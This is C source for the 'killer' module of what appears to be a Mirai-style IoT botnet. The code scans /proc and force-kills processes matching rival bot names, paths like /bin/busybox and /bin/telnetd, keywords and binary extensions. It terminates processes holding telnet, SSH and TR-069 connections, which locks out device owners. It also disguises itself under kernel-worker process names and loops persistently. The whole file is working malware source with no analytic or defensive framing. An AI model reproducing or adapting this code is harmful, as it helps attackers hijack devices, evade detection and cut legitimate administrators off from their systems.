#define _GNU_SOURCE

#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include <arpa/inet.h>
#include <linux/limits.h>
#include <sys/types.h>
#include <dirent.h>
#include <signal.h>
#include <fcntl.h>
#include <time.h>
#include <string.h>
#include <errno.h>
#include <sys/stat.h>
#include <ctype.h>
#include <sys/wait.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <sys/prctl.h>

#include "includes.h"
#include "killer.h"
#include "table.h"
#include "util.h"

int killer_pid = 0;
static pid_t self_pid = 0;

/* Lock file to prevent multiple killer instances */
#define KILLER_LOCK_FILE "/tmp/.vn_lock"

static int killer_lock(void)
{
    int fd = open(KILLER_LOCK_FILE, O_CREAT | O_WRONLY | O_EXCL, 0644);
    if (fd == -1)
    {
        /* Lock file exists, check if the process is still alive */
        fd = open(KILLER_LOCK_FILE, O_RDONLY);
        if (fd != -1)
        {
            char buf[16];
            int len = read(fd, buf, sizeof(buf) - 1);
            if (len > 0)
            {
                buf[len] = '\0';
                pid_t old_pid = atoi(buf);
                if (old_pid > 0 && kill(old_pid, 0) == 0)
                {
                    close(fd);
                    return -1; /* Another instance is running */
                }
            }
            close(fd);
            unlink(KILLER_LOCK_FILE);
        }
        fd = open(KILLER_LOCK_FILE, O_CREAT | O_WRONLY | O_EXCL, 0644);
        if (fd == -1) return -1;
    }
    char pid_buf[16];
    snprintf(pid_buf, sizeof(pid_buf), "%d", getpid());
    write(fd, pid_buf, strlen(pid_buf));
    close(fd);
    return 0;
}

static void killer_unlock(void)
{
    unlink(KILLER_LOCK_FILE);
}

/* Extended competitor process name blacklist */
static const char *competitor_names[] = {
    /* Generic bot names */
    "bot", "botnet", "mirai", "mirai1", "mirai2", "mirai-arm",
    "mirai-arm7", "mirai-mips", "mirai-x86", "mirai-ppc",
    "moobot", "mootbot", "fbot", "sora", "omega", "robo",
    "hakai", "kira", "nebula", "shadowbot", "darkbot",
    "stormbot", "reaper", "ircbot", "pybot", "gafgyt",
    "tsunami", "kaiten", "dvrbot", "lightaidra", "japan",
    "newaidra", "elknot", "census", "nbot",
    /* Common rival binary paths */
    "/bin/busybox", "/bin/systemd-udevd", "/usr/bin",
    "/tmp/vietnam", "/tmp/vietnam_patch", "/tmp/vietnamnetwork",
    "/tmp/bot", "/tmp/bot.arm", "/tmp/bot.mips", "/tmp/bot.x86",
    "/tmp/dlr", "/tmp/.bot", "/tmp/.mirai", "/tmp/.scan",
    "/tmp/1", "/tmp/2", "/tmp/3", "/tmp/4",
    "/var/vietnambot", "/var/vietnambot_patch", "/var/VietnamBot",
    "/var/vietnamnet", "/var/bot", "/var/.bot", "/var/.mirai",
    "/var/run/bot", "/var/run/.bot",
    "/bin/watchdog", "/bin/telnetd", "/bin/ftp",
    /* Process names commonly used by competitors */
    "test", "scan", "brute", "loader", "spreader",
    "telnet", "sshscan", "netbot", "rbot", "lbot",
    "exploit", "pwn", "hack", "ddos", "flood",
    "anarchy", "chaos", "plague", "venom",
    NULL
};

/* Extended executable extensions to kill */
static const char *kill_extensions[] = {
    ".x86", ".x86_64", ".arm", ".arm5", ".arm6", ".arm7",
    ".mips", ".mipsel", ".sh4", ".ppc", ".m68k", ".sparc",
    ".i586", ".i686", ".aarch64", ".armv4l", ".armv5l", ".armv6l", ".armv7l",
    NULL
};

/* Network ports commonly used by competitors to kill connections */
static const uint16_t kill_ports[] = {
    23,    /* Telnet */
    2323,  /* Alt Telnet */
    22,    /* SSH */
    2222,  /* Alt SSH */
    7547,  /* TR-069 */
    5555,  /* Common bot port */
    7777,  /* Common bot port */
    9090,  /* Common C2 */
    8080,  /* Alt HTTP */
    0      /* Sentinel */
};

/* Check if a PID is our own process or parent */
static int is_self_pid(pid_t pid)
{
    if (pid == self_pid || pid == getppid() || pid == getpid())
        return 1;

    /* Check if PID belongs to our process group */
    if (getsid(pid) == getsid(self_pid) && pid < self_pid)
        return 1;

    return 0;
}

/* Kill process by reading /proc/PID/status Name: field */
static void kill_by_name(pid_t pid, const char *process_name)
{
    if (is_self_pid(pid)) return;

    int i;
    for (i = 0; competitor_names[i] != NULL; i++)
    {
        if (strcmp(process_name, competitor_names[i]) == 0)
        {
            #ifdef DEBUG
            printf("[killer] Name match: %s (PID: %d)\n", process_name, pid);
            #endif
            kill(pid, SIGKILL);
            return;
        }
    }
}

/* Kill process by reading /proc/PID/cmdline (full command with args) */
static void kill_by_cmdline(pid_t pid)
{
    if (is_self_pid(pid)) return;

    char cmdline_path[64];
    snprintf(cmdline_path, sizeof(cmdline_path), "/proc/%d/cmdline", pid);

    int fd = open(cmdline_path, O_RDONLY);
    if (fd == -1) return;

    char cmdline[512];
    memset(cmdline, 0, sizeof(cmdline));
    int len = read(fd, cmdline, sizeof(cmdline) - 1);
    close(fd);

    if (len <= 0) return;

    /* Replace null bytes with spaces for string matching */
    int j;
    for (j = 0; j < len; j++)
    {
        if (cmdline[j] == '\0') cmdline[j] = ' ';
    }
    cmdline[len] = '\0';

    /* Convert to lowercase for case-insensitive matching */
    char lower_cmd[512];
    for (j = 0; j < len && j < (int)sizeof(lower_cmd) - 1; j++)
    {
        lower_cmd[j] = tolower((unsigned char)cmdline[j]);
    }
    lower_cmd[j] = '\0';

    /* Check against competitor keywords */
    const char *keywords[] = {
        "mirai", "bot", "botnet", "ddos", "flood", "scan",
        "brute", "exploit", "loader", "spreader", "telnet",
        "moobot", "fbot", "sora", "omega", "hakai", "kira",
        "gafgyt", "tsunami", "kaiten", "dvrbot", "reaper",
        "shadowbot", "darkbot", "stormbot", "ircbot", "nbot",
        NULL
    };

    int i;
    for (i = 0; keywords[i] != NULL; i++)
    {
        if (strstr(lower_cmd, keywords[i]) != NULL)
        {
            #ifdef DEBUG
            printf("[killer] Cmdline match: keyword=%s in '%s' (PID: %d)\n", keywords[i], cmdline, pid);
            #endif
            kill(pid, SIGKILL);
            return;
        }
    }
}

/* Kill competitor processes by name and cmdline */
void killer_competitors(void)
{
    DIR *dir;
    struct dirent *entry;

    dir = opendir("/proc");
    if (dir == NULL) {
        #ifdef DEBUG
        perror("[killer] Failed to open /proc");
        #endif
        return;
    }

    while ((entry = readdir(dir)) != NULL)
    {
        if (entry->d_type != DT_DIR) continue;

        int pid = atoi(entry->d_name);
        if (pid <= 0 || is_self_pid(pid)) continue;

        /* Method 1: Check /proc/PID/status Name field */
        char status_path[512];
        snprintf(status_path, sizeof(status_path), "/proc/%s/status", entry->d_name);

        FILE *status_file = fopen(status_path, "r");
        if (status_file != NULL)
        {
            char line[256];
            char process_name[256] = "";

            while (fgets(line, sizeof(line), status_file) != NULL)
            {
                if (strncmp(line, "Name:", 5) == 0)
                {
                    sscanf(line + 6, "%255s", process_name);
                    break;
                }
            }
            fclose(status_file);

            if (strlen(process_name) > 0)
                kill_by_name(pid, process_name);
        }

        /* Method 2: Check /proc/PID/cmdline for deeper detection */
        kill_by_cmdline(pid);
    }

    closedir(dir);
}

/* Kill processes by executable extension (rival bot binaries) */
void killer_exe(void)
{
    while (1)
    {
        DIR *dir = opendir("/proc");
        struct dirent *entry;

        if (dir == NULL) {
            #ifdef DEBUG
            perror("[killer] Error opening /proc");
            #endif
            return;
        }

        while ((entry = readdir(dir)) != NULL)
        {
            if (entry->d_type != DT_DIR) continue;

            int pid = atoi(entry->d_name);
            if (pid <= 0 || is_self_pid(pid)) continue;

            char exe_path[1024];
            snprintf(exe_path, sizeof(exe_path), "/proc/%d/exe", pid);

            char target_path[1024];
            ssize_t target_len = readlink(exe_path, target_path, sizeof(target_path) - 1);
            if (target_len == -1) continue;

            target_path[target_len] = '\0';

            const char *extension = strrchr(target_path, '.');
            if (extension == NULL) continue;

            int i;
            for (i = 0; kill_extensions[i] != NULL; i++)
            {
                if (strcmp(extension, kill_extensions[i]) == 0)
                {
                    #ifdef DEBUG
                    printf("[killer] Ext match: %s (PID: %d)\n", target_path, pid);
                    #endif
                    kill(pid, SIGKILL);
                    break;
                }
            }
        }

        closedir(dir);
        sleep(5);
    }
}

/* Kill network connections on competitor ports using /proc/net/tcp */
static void killer_net(void)
{
    FILE *fp = fopen("/proc/net/tcp", "r");
    if (fp == NULL) return;

    char line[256];
    /* Skip header line */
    if (fgets(line, sizeof(line), fp) == NULL) { fclose(fp); return; }

    while (fgets(line, sizeof(line), fp) != NULL)
    {
        unsigned int local_ip, local_port_hex, remote_ip, remote_port_hex;
        unsigned int state;

        /* Parse: sl local_address rem_address st ... */
        if (sscanf(line, " %*d: %x:%x %x:%x %x",
                   &local_ip, &local_port_hex,
                   &remote_ip, &remote_port_hex,
                   &state) != 5)
            continue;

        uint16_t local_port = (uint16_t)local_port_hex;
        uint16_t remote_port = (uint16_t)remote_port_hex;

        /* Only kill ESTABLISHED (01) or SYN_SENT (02) connections */
        if (state != 0x01 && state != 0x02) continue;

        int i;
        for (i = 0; kill_ports[i] != 0; i++)
        {
            if (local_port == kill_ports[i] || remote_port == kill_ports[i])
            {
                /* Find the owning PID from /proc */
                DIR *proc = opendir("/proc");
                if (proc == NULL) break;

                struct dirent *ent;
                while ((ent = readdir(proc)) != NULL)
                {
                    if (ent->d_type != DT_DIR) continue;
                    int pid = atoi(ent->d_name);
                    if (pid <= 0 || is_self_pid(pid)) continue;

                    char fd_path[128];
                    snprintf(fd_path, sizeof(fd_path), "/proc/%d/fd", pid);

                    DIR *fd_dir = opendir(fd_path);
                    if (fd_dir == NULL) continue;

                    struct dirent *fd_ent;
                    while ((fd_ent = readdir(fd_dir)) != NULL)
                    {
                        char link_path[256], target[256];
                        snprintf(link_path, sizeof(link_path), "%s/%s", fd_path, fd_ent->d_name);

                        ssize_t len = readlink(link_path, target, sizeof(target) - 1);
                        if (len == -1) continue;
                        target[len] = '\0';

                        /* Check if this fd is a socket matching the port */
                        if (strncmp(target, "socket:", 7) == 0)
                        {
                            /* Kill the process owning this socket on a target port */
                            kill(pid, SIGKILL);
                            #ifdef DEBUG
                            printf("[killer] Net kill: PID %d on port %d\n", pid, kill_ports[i]);
                            #endif
                            break;
                        }
                    }
                    closedir(fd_dir);
                }
                closedir(proc);
                break;
            }
        }
    }
    fclose(fp);
}

/* Clean up zombie child processes */
static void reap_children(void)
{
    int status;
    pid_t pid;
    while ((pid = waitpid(-1, &status, WNOHANG)) > 0)
    {
        #ifdef DEBUG
        printf("[killer] Reaped child PID %d\n", pid);
        #endif
    }
}

void killer_kill(void)
{
    if (killer_pid != 0)
        kill(killer_pid, 9);
    killer_unlock();
}

void killer_init(void)
{
    self_pid = getpid();

    /* Try to acquire lock - only one killer instance */
    if (killer_lock() == -1)
    {
        #ifdef DEBUG
        printf("[killer] Another instance already running, aborting.\n");
        #endif
        return;
    }

    /* Set process name to something innocuous */
    prctl(PR_SET_NAME, "kworker/0:1", NULL, NULL, NULL);

    killer_pid = fork();
    if (killer_pid != 0)
        return;

    /* Child: set self_pid for the forked process */
    self_pid = getpid();

    #ifdef DEBUG
    printf("[killer] Initialized, PID: %d\n", self_pid);
    #endif

    while (1)
    {
        /* Reap any zombie children first */
        reap_children();

        /* Fork: one child kills by extension, parent kills by name + network */
        pid_t pid = fork();

        if (pid == 0)
        {
            /* Grandchild: kill by executable extension */
            prctl(PR_SET_NAME, "kworker/1:2", NULL, NULL, NULL);
            killer_exe();
            _exit(0);
        }
        else if (pid > 0)
        {
            /* Child: kill competitors by name + cmdline + network */
            killer_competitors();
            killer_net();
        }
        else
        {
            #ifdef DEBUG
            printf("[killer] Fork failed: %s\n", strerror(errno));
            #endif
        }

        sleep(10);
    }
}
